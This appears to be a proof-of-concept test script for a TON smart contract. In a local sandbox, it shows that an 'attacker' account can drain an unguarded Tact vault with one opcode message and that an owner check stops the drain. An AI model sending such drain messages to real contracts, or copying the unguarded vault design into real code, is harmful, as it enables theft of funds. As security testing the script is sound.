const { build, createVirtualFileSystem, stdLibFiles } = require('@tact-lang/compiler');
const { Blockchain } = require('@ton/sandbox');
const { beginCell, toNano, contractAddress, Cell } = require('@ton/core');
const fs=require('fs'); const path=require('path');
async function compile(guarded){
  let src=fs.readFileSync(path.join(__dirname,'vault.tact'),'utf8');
  if(guarded) src=src.replace('// GUARD','require(sender() == self.owner, "not owner");');
  const project=createVirtualFileSystem(process.cwd(), {'main.tact': Buffer.from(src).toString('base64')}, false);
  const stdlib=createVirtualFileSystem('/', stdLibFiles);
  const r=await build({config:{name:'Vault',path:'main.tact',output:'out'}, project, stdlib});
  if(!r.ok) throw new Error('tact compile failed');
  const pkg=JSON.parse(project.readFile(process.cwd()+'/out/Vault_Vault.pkg').toString());
  return Cell.fromBase64(pkg.code);
}
async function scenario(guarded, asOwner){
  const bc=await Blockchain.create();
  const owner=await bc.treasury('owner'); const attacker=await bc.treasury('attacker');
  const code=await compile(guarded);
  const data=beginCell().storeUint(0,1).storeAddress(owner.address).endCell();
  const addr=contractAddress(0,{code,data});
  await owner.send({to:addr,value:toNano('5'),init:{code,data},body:beginCell().endCell(), bounce:false});
  const sender=asOwner?owner:attacker;
  const before=(await bc.getContract(sender.address)).balance;
  await sender.send({to:addr,value:toNano('0.1'),body:beginCell().storeUint(593874976,32).endCell()});
  const vault=(await bc.getContract(addr)).balance;
  const after=(await bc.getContract(sender.address)).balance;
  return {vault_balance: vault.toString(), sender_delta:(after-before).toString()};
}
(async()=>{
  const vuln=await scenario(false,false);
  const guarded=await scenario(true,false);
  const positive=await scenario(true,true);
  const proven = BigInt(vuln.vault_balance) < toNano('0.01') && BigInt(guarded.vault_balance) > toNano('4') && BigInt(positive.vault_balance) < toNano('0.01');
  console.log(JSON.stringify({vulnerable_attacker:vuln,guarded_attacker:guarded,guarded_owner:positive,proven}));
  process.exit(proven?0:1);
})().catch(e=>{console.error(e.message);process.exit(2)});
